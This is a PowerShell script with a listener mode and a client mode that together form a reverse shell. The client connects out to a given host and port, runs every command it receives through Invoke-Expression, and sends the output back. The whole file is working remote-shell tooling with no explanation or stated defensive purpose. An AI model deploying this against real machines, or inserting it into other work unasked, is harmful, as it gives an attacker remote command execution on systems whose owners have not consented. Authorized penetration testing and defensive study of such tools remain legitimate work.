
[CmdletBinding(DefaultParameterSetName = 'Client')]
param(
    [Parameter(ParameterSetName = 'Server', Mandatory = $true)]
    [switch]
    $Listen,

    [Parameter(Mandatory = $true)]
    [int]
    $Port,

    [Parameter(ParameterSetName = 'Client', Mandatory = $true)]
    [string]
    $Target
)

$encoding = [System.Text.Encoding]::UTF8
$bufferSize = 4096

function Server-Loop {
    param([int]$Port)

    $listener = $null
    $client = $null
    $stream = $null
    try {
        $endpoint = [System.Net.IPEndPoint]::new([System.Net.IPAddress]::Any, $Port)
        $listener = [System.Net.Sockets.TcpListener]::new($endpoint)
        $listener.Start()
        Write-Host "[*] Listening on 0.0.0.0:$Port"

        $client = $listener.AcceptTcpClient()
        $stream = $client.GetStream()
        $remoteEndpoint = $client.Client.RemoteEndPoint
        Write-Host "[*] Accepted connection from $remoteEndpoint"

        while ($client.Connected) {
            $buffer = New-Object byte[] $bufferSize
            $bytesRead = $stream.Read($buffer, 0, $buffer.Length)

            if ($bytesRead -eq 0) {
                Write-Host "`n[*] Client disconnected."
                break
            }

            $promptAndOutput = $encoding.GetString($buffer, 0, $bytesRead)
            Write-Host -NoNewline $promptAndOutput
            $command = Read-Host

            $commandBytes = $encoding.GetBytes($command + "`n") # Add newline for client's ReadLine
            $stream.Write($commandBytes, 0, $commandBytes.Length)

            if ($command.Trim().ToLower() -eq 'exit') {
                Write-Host "[*] Exiting server."
                break
            }
        }
    }
    catch [System.Net.Sockets.SocketException] {
        Write-Error "[!] Bind failed on port ${Port}: $($_.Exception.Message). Is the port already in use?"
    }
    catch {
        Write-Error "[!] Error: $($_.Exception.Message)"
    }
    finally {
        if ($stream) { $stream.Close() }
        if ($client) { $client.Close() }
        if ($listener) { $listener.Stop() }
    }
}

function Client-Loop {
    param([string]$Target, [int]$Port)

    $client = $null
    $stream = $null
    $prompt = "Hey, Dash? PS> "

    try {
        $client = [System.Net.Sockets.TcpClient]::new()
        $client.Connect($Target, $Port)
        Write-Host "[*] Connected to ${Target}:${Port}"

        $stream = $client.GetStream()
        $reader = [System.IO.StreamReader]::new($stream, $encoding)

        $initialPromptBytes = $encoding.GetBytes($prompt)
        $stream.Write($initialPromptBytes, 0, $initialPromptBytes.Length)

        while ($client.Connected) {
            $command = $reader.ReadLine()

            if ($null -eq $command) { # Stream closed
                break
            }
            if ($command.ToLower() -eq 'exit') {
                break
            }

            $output = ""
            try {
                $output = Invoke-Expression $command 2>&1 | Out-String
            }
            catch {
                $output = "Failed to execute command: $($_.Exception.Message)`n"
            }

            $response = "$output$prompt"
            $responseBytes = $encoding.GetBytes($response)
            $stream.Write($responseBytes, 0, $responseBytes.Length)
        }
    }
    catch [System.Net.Sockets.SocketException] {
        if ($_.Exception.SocketErrorCode -eq 'ConnectionRefused') {
            Write-Error "[!] Connection to ${Target}:${Port} failed. Is the server listening?"
        }
        elseif ($_.Exception.SocketErrorCode -eq 'HostNotFound') {
            Write-Error "[!] Hostname could not be resolved: $Target"
        }
        else {
            Write-Error "[!] Socket Error: $($_.Exception.Message)"
        }
    }
    catch {
        Write-Error "[!] Error: $($_.Exception.Message)"
    }
    finally {
        Write-Host "[*] Closing connection."
        if ($reader) { $reader.Close() }
        if ($stream) { $stream.Close() }
        if ($client) { $client.Close() }
    }
}

if ($Listen.IsPresent) {
    Server-Loop -Port $Port
}
else {
    Client-Loop -Target $Target -Port $Port
}